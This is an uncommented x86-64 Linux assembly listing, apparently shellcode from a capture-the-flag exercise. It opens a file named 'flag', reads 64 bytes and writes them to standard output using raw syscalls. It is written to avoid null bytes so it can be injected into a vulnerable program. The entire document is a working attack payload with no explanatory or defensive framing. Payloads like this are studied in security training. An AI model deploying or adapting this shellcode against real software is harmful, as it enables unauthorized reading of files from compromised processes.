.intel_syntax noprefix
.global _start
_start:
    xor edx,edx
    push rdx
    mov eax,0x67616c66
    push rax
    mov rdi,rsp
    xor eax,eax
    mov al,2
    xor rsi,rsi
    syscall
    sub rsp,0x40
    mov rsi,rsp
    mov rdx,rax
    mov rdi,rdx
    xor eax,eax
    xor edx,edx
    mov dl,0x40
    syscall
    mov rdx,rax
    push 1
    pop rdi
    xor eax,eax
    mov al,1
    syscall
    xor eax,eax
    mov al,60
    syscall
